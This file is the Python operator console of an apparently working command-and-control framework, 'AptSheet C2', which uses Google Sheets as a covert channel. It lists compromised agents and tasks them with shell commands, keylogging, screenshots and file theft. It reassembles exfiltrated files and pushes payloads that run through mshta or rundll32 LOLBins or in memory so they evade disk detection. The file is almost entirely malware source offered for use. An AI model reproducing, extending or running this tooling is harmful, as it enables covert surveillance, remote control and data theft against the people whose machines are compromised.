#!/usr/bin/env python3
"""
C2 CLI - Command-line interface for operator
"""
import sys
import argparse
import base64
import hashlib
import os
from pathlib import Path

# Add project root to path BEFORE importing anything
_project_root = str(Path(__file__).parent.parent)
if _project_root not in sys.path:
    sys.path.insert(0, _project_root)

from common.config import MASTER_SHEET_ID, C2_CREDENTIALS, CHUNK_SIZE
from common.utils import get_timestamp, generate_task_id
from common.sheet_manager import MasterSheetManager, AgentSheetManager

# Import server modules
try:
    from server.agent_session import AgentSession
    from server.file_reconstructor import FileReconstructor
except (ImportError, ModuleNotFoundError):
    # Running directly from server/ directory
    from agent_session import AgentSession
    from file_reconstructor import FileReconstructor


class C2CLI:
    """Command-line interface for C2 operations"""

    def __init__(self):
        self.master_manager = MasterSheetManager(C2_CREDENTIALS, MASTER_SHEET_ID)
        self.file_reconstructor = FileReconstructor()

    def list_agents(self):
        """List all registered agents"""
        agents = self.master_manager.get_all_agents()

        if not agents:
            print("\n[·] No agents registered\n")
            return

        print(f"\n{'=' * 100}")
        print(f"{'Agent ID':<12} {'Hostname':<20} {'OS':<25} {'Status':<10} {'Last Beacon':<20}")
        print(f"{'=' * 100}")

        for agent in agents:
            agent_id = agent.get('Agent_ID', '')[:8]
            hostname = agent.get('Hostname', 'unknown')[:20]
            os_info = agent.get('OS', 'unknown')[:25]
            status = agent.get('Status', 'unknown')
            last_beacon = agent.get('Last_Beacon', 'never')[:20]

            print(f"{agent_id:<12} {hostname:<20} {os_info:<25} {status:<10} {last_beacon:<20}")

        print(f"{'=' * 100}")
        print(f"Total: {len(agents)} agent(s)\n")

    def show_agent(self, agent_id: str):
        """Show detailed info for specific agent"""
        agents = self.master_manager.get_all_agents()

        # Find agent
        agent = None
        for a in agents:
            if a.get('Agent_ID', '').startswith(agent_id):
                agent = a
                break

        if not agent:
            print(f"\n[!] Agent not found: {agent_id}\n")
            return

        # Create session
        session = AgentSession(
            agent_id=agent.get('Agent_ID'),
            sheet_id=agent.get('Sheet_ID'),
            hostname=agent.get('Hostname'),
            os_info=agent.get('OS'),
            first_seen=agent.get('First_Seen')
        )

        print(f"\n{'=' * 80}")
        print(f"AGENT DETAILS")
        print(f"{'=' * 80}")
        print(f"Agent ID:     {session.agent_id}")
        print(f"Sheet ID:     {session.sheet_id}")
        print(f"Hostname:     {session.hostname}")
        print(f"OS:           {session.os_info}")
        print(f"Status:       {agent.get('Status')}")
        print(f"First Seen:   {session.first_seen}")
        print(f"Last Beacon:  {agent.get('Last_Beacon')}")

        # Get heartbeats
        print(f"\n--- Recent Heartbeats ---")
        heartbeats = session.get_heartbeats(5)
        if heartbeats:
            for hb in heartbeats[-5:]:
                print(f"  {hb.get('Timestamp')} | CPU: {hb.get('CPU_Percent')}% | MEM: {hb.get('Memory_Percent')}%")
        else:
            print("  No heartbeats recorded")

        # Get tasks
        print(f"\n--- Tasks ---")
        tasks = session.get_all_tasks()
        if tasks:
            for task in tasks[-10:]:
                status_icon = {
                    'pending': '⏳',
                    'running': '▶',
                    'completed': '✓',
                    'failed': '✗'
                }.get(task.get('Status'), '?')

                print(f"  {status_icon} [{task.get('Task_ID')}] {task.get('Command')} {task.get('Args')}")
                if task.get('Result'):
                    print(f"     Result: {task.get('Result')}")
        else:
            print("  No tasks")

        print(f"{'=' * 80}\n")

    def task_agent(self, agent_id: str, command: str, args: str = ''):
        """Create task for agent"""
        agents = self.master_manager.get_all_agents()

        # Find agent
        agent = None
        for a in agents:
            if a.get('Agent_ID', '').startswith(agent_id):
                agent = a
                break

        if not agent:
            print(f"\n[!] Agent not found: {agent_id}\n")
            return

        # Create session
        session = AgentSession(
            agent_id=agent.get('Agent_ID'),
            sheet_id=agent.get('Sheet_ID'),
            hostname=agent.get('Hostname'),
            os_info=agent.get('OS'),
            first_seen=agent.get('First_Seen')
        )

        # Create task
        task_id = generate_task_id()
        timestamp = get_timestamp()

        try:
            session.create_task(task_id, command, args, timestamp)

            print(f"\n[+] Task created successfully")
            print(f"    Task ID:  {task_id}")
            print(f"    Agent:    {session.hostname} ({session.agent_id[:8]})")
            print(f"    Command:  {command}")
            print(f"    Args:     {args}")
            print(f"    Created:  {timestamp}")
            print(f"\n[*] Agent will execute on next poll\n")

        except Exception as e:
            print(f"\n[!] Failed to create task: {e}\n")

    def retrieve_files(self, agent_id: str = None):
        """Retrieve and reconstruct files from agent(s)"""
        agents = self.master_manager.get_all_agents()

        # Filter by agent_id if provided
        if agent_id:
            agents = [a for a in agents if a.get('Agent_ID', '').startswith(agent_id)]

        if not agents:
            print(f"\n[!] No agents found\n")
            return

        print(f"\n[*] Retrieving files from {len(agents)} agent(s)...\n")

        total_reconstructed = 0

        for agent in agents:
            print(f"\n--- Agent: {agent.get('Hostname')} ({agent.get('Agent_ID', '')[:8]}) ---")

            session = AgentSession(
                agent_id=agent.get('Agent_ID'),
                sheet_id=agent.get('Sheet_ID'),
                hostname=agent.get('Hostname'),
                os_info=agent.get('OS'),
                first_seen=agent.get('First_Seen')
            )

            # Get exfiltration data
            exfil_data = session.get_exfil_data()

            if not exfil_data:
                print("  No data to retrieve")
                continue

            # Reconstruct all sessions
            results = self.file_reconstructor.reconstruct_all(exfil_data, agent.get('Agent_ID'))

            reconstructed = sum(1 for path in results.values() if path is not None)
            total_reconstructed += reconstructed

            print(f"  Reconstructed: {reconstructed} file(s)")

        print(f"\n[+] Total reconstructed: {total_reconstructed} file(s)\n")

    def list_files(self):
        """List all reconstructed files"""
        files = self.file_reconstructor.list_reconstructed_files()

        if not files:
            print("\n[·] No reconstructed files\n")
            return

        print(f"\n{'=' * 100}")
        print(f"{'Filename':<60} {'Size':<15}")
        print(f"{'=' * 100}")

        for f in files:
            print(f"{f['filename']:<60} {f['size_human']:<15}")

        print(f"{'=' * 100}")
        print(f"Total: {len(files)} file(s)\n")

    def upload_payload(self, agent_id: str, payload_path: str, lolbin_method: str = 'auto'):
        """
        Upload payload to agent's sheet for execution via LOLBin

        Maintains Google Sheets-only architecture:
        1. Upload payload chunks to agent's sheet
        2. Create execute_payload task
        3. Agent downloads from sheet and executes

        Args:
            agent_id: Target agent ID
            payload_path: Local path to payload file
            lolbin_method: Execution method (mshta, rundll32, auto, etc.)
        """
        if not os.path.exists(payload_path):
            print(f"\n[!] Payload file not found: {payload_path}\n")
            return

        # Find agent
        agents = self.master_manager.get_all_agents()
        agent = None
        for a in agents:
            if a.get('Agent_ID', '').startswith(agent_id):
                agent = a
                break

        if not agent:
            print(f"\n[!] Agent not found: {agent_id}\n")
            return

        print(f"\n[*] Uploading payload to Google Sheets...")
        print(f"    Agent:    {agent.get('Hostname')} ({agent.get('Agent_ID')[:8]})")
        print(f"    Payload:  {payload_path}")
        print(f"    Method:   {lolbin_method}")

        try:
            # Read payload file
            with open(payload_path, 'rb') as f:
                payload_bytes = f.read()

            # Calculate hash
            payload_hash = hashlib.sha256(payload_bytes).hexdigest()
            payload_size = len(payload_bytes)

            print(f"    Size:     {payload_size} bytes ({payload_size / 1024:.2f} KB)")
            print(f"    SHA256:   {payload_hash[:32]}...")

            # Encode payload
            payload_encoded = base64.b64encode(payload_bytes).decode('utf-8')

            # Chunk payload
            chunks = []
            for i in range(0, len(payload_encoded), CHUNK_SIZE):
                chunk = payload_encoded[i:i + CHUNK_SIZE]
                chunks.append(chunk)

            total_chunks = len(chunks)
            # Generate session ID
            import uuid
            session_id = f"payload_{uuid.uuid4().hex[:12]}"

            print(f"    Chunks:   {total_chunks}")
            print(f"    Session:  {session_id}")

            # Upload chunks to agent's sheet
            sheet_manager = AgentSheetManager(C2_CREDENTIALS, agent.get('Sheet_ID'))

            for idx, chunk in enumerate(chunks):
                timestamp = get_timestamp()
                # Store metadata in first chunk
                metadata = f"filename:{os.path.basename(payload_path)}|hash:{payload_hash}" if idx == 0 else ""

                sheet_manager.write_exfil_chunk(
                    timestamp=timestamp,
                    session_id=session_id,
                    chunk_index=idx,
                    total_chunks=total_chunks,
                    payload=chunk,
                    data_type=f"payload|{metadata}"
                )

                if (idx + 1) % 10 == 0:
                    print(f"    Progress: {idx + 1}/{total_chunks} chunks uploaded")

            print(f"[+] Payload uploaded to Google Sheets successfully!")

            # Create execute_payload task
            task_id = generate_task_id()
            task_args = f"{session_id}|{lolbin_method}"

            session = AgentSession(
                agent_id=agent.get('Agent_ID'),
                sheet_id=agent.get('Sheet_ID'),
                hostname=agent.get('Hostname'),
                os_info=agent.get('OS'),
                first_seen=agent.get('First_Seen')
            )

            session.create_task(task_id, 'execute_payload', task_args, get_timestamp())

            print(f"[+] Execution task created")
            print(f"    Task ID:  {task_id}")
            print(f"    Command:  execute_payload")
            print(f"    Args:     {task_args}")
            print(f"\n[*] Agent will download from Sheets and execute on next poll\n")

        except Exception as e:
            print(f"\n[!] Upload failed: {e}\n")

    def upload_script(self, agent_id: str, script_path: str, script_type: str = 'python'):
        """
        Upload script to agent's sheet for memory execution

        Args:
            agent_id: Target agent ID
            script_path: Local path to script file
            script_type: Script type (python, powershell, bash)
        """
        if not os.path.exists(script_path):
            print(f"\n[!] Script file not found: {script_path}\n")
            return

        # Find agent
        agents = self.master_manager.get_all_agents()
        agent = None
        for a in agents:
            if a.get('Agent_ID', '').startswith(agent_id):
                agent = a
                break

        if not agent:
            print(f"\n[!] Agent not found: {agent_id}\n")
            return

        print(f"\n[*] Uploading script to Google Sheets...")
        print(f"    Agent:  {agent.get('Hostname')} ({agent.get('Agent_ID')[:8]})")
        print(f"    Script: {script_path}")
        print(f"    Type:   {script_type}")

        try:
            # Read script
            with open(script_path, 'rb') as f:
                script_bytes = f.read()

            script_size = len(script_bytes)
            print(f"    Size:   {script_size} bytes")

            # Encode
            script_encoded = base64.b64encode(script_bytes).decode('utf-8')

            # Chunk
            chunks = []
            for i in range(0, len(script_encoded), CHUNK_SIZE):
                chunk = script_encoded[i:i + CHUNK_SIZE]
                chunks.append(chunk)

            total_chunks = len(chunks)
            # Generate session ID
            import uuid
            session_id = f"script_{uuid.uuid4().hex[:12]}"

            print(f"    Chunks:  {total_chunks}")
            print(f"    Session: {session_id}")

            # Upload chunks
            sheet_manager = AgentSheetManager(C2_CREDENTIALS, agent.get('Sheet_ID'))

            for idx, chunk in enumerate(chunks):
                timestamp = get_timestamp()
                sheet_manager.write_exfil_chunk(
                    timestamp=timestamp,
                    session_id=session_id,
                    chunk_index=idx,
                    total_chunks=total_chunks,
                    payload=chunk,
                    data_type="script"
                )

            print(f"[+] Script uploaded to Google Sheets successfully!")

            # Create execute_script task
            task_id = generate_task_id()
            task_args = f"{session_id}|{script_type}"

            session = AgentSession(
                agent_id=agent.get('Agent_ID'),
                sheet_id=agent.get('Sheet_ID'),
                hostname=agent.get('Hostname'),
                os_info=agent.get('OS'),
                first_seen=agent.get('First_Seen')
            )

            session.create_task(task_id, 'execute_script', task_args, get_timestamp())

            print(f"[+] Execution task created (memory-only)")
            print(f"    Task ID: {task_id}")
            print(f"\n[*] Script will execute in memory (no disk writes)\n")

        except Exception as e:
            print(f"\n[!] Upload failed: {e}\n")


def main():
    """Main CLI entry point"""
    parser = argparse.ArgumentParser(
        description='AptSheet C2 CLI - Command & Control Interface',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
Commands:
  list                List all registered agents
  show AGENT_ID       Show detailed info for an agent
  task AGENT_ID       Create task for agent
  retrieve            Retrieve and reconstruct files
  files               List reconstructed files
  upload-payload      Upload payload via Google Sheets for LOLBin execution
  upload-script       Upload script via Google Sheets for memory execution

Examples:
  # List all agents
  python cli.py list

  # Show agent details
  python cli.py show a1b2c3d4

  # Task agent to download file
  python cli.py task a1b2c3d4 download /etc/hosts

  # Task agent to run shell command
  python cli.py task a1b2c3d4 shell "whoami"

  # Task agent to capture screenshot
  python cli.py task a1b2c3d4 screenshot screenshot.png

  # Task agent to start keylogger
  python cli.py task a1b2c3d4 keylog_start

  # Task agent to stop keylogger
  python cli.py task a1b2c3d4 keylog_stop

  # Task agent to dump captured keystrokes
  python cli.py task a1b2c3d4 keylog_dump

  # Upload payload via Google Sheets (then execute via LOLBin)
  python cli.py upload-payload a1b2c3d4 payload.exe --method mshta

  # Upload script for memory execution (no disk writes)
  python cli.py upload-script a1b2c3d4 script.py --type python

  # Retrieve files from all agents
  python cli.py retrieve

  # Retrieve files from specific agent
  python cli.py retrieve --agent a1b2c3d4

  # List reconstructed files
  python cli.py files
        '''
    )

    subparsers = parser.add_subparsers(dest='command', help='Command to execute')

    # list command
    subparsers.add_parser('list', help='List all agents')

    # show command
    show_parser = subparsers.add_parser('show', help='Show agent details')
    show_parser.add_argument('agent_id', help='Agent ID (can be partial)')

    # task command
    task_parser = subparsers.add_parser('task', help='Create task for agent')
    task_parser.add_argument('agent_id', help='Agent ID (can be partial)')
    task_parser.add_argument('cmd', help='Command (download, shell, sysinfo, ls, pwd, screenshot, keylog_start, keylog_stop, keylog_dump)')
    task_parser.add_argument('args', nargs='?', default='', help='Command arguments')

    # retrieve command
    retrieve_parser = subparsers.add_parser('retrieve', help='Retrieve and reconstruct files')
    retrieve_parser.add_argument('--agent', help='Specific agent ID (optional)')

    # files command
    subparsers.add_parser('files', help='List reconstructed files')

    # upload-payload command
    upload_payload_parser = subparsers.add_parser('upload-payload',
                                                   help='Upload payload via Google Sheets')
    upload_payload_parser.add_argument('agent_id', help='Agent ID (can be partial)')
    upload_payload_parser.add_argument('payload_path', help='Path to payload file')
    upload_payload_parser.add_argument('--method', default='auto',
                                      help='LOLBin method (mshta, rundll32, auto, etc.)')

    # upload-script command
    upload_script_parser = subparsers.add_parser('upload-script',
                                                 help='Upload script via Google Sheets (memory execution)')
    upload_script_parser.add_argument('agent_id', help='Agent ID (can be partial)')
    upload_script_parser.add_argument('script_path', help='Path to script file')
    upload_script_parser.add_argument('--type', default='python',
                                     choices=['python', 'powershell', 'bash'],
                                     help='Script type')

    args = parser.parse_args()

    if not args.command:
        parser.print_help()
        return

    cli = C2CLI()

    # Execute command
    if args.command == 'list':
        cli.list_agents()

    elif args.command == 'show':
        cli.show_agent(args.agent_id)

    elif args.command == 'task':
        cli.task_agent(args.agent_id, args.cmd, args.args)

    elif args.command == 'retrieve':
        cli.retrieve_files(args.agent)

    elif args.command == 'upload-payload':
        cli.upload_payload(args.agent_id, args.payload_path, args.method)

    elif args.command == 'upload-script':
        cli.upload_script(args.agent_id, args.script_path, args.type)

    elif args.command == 'files':
        cli.list_files()


if __name__ == '__main__':
    main()
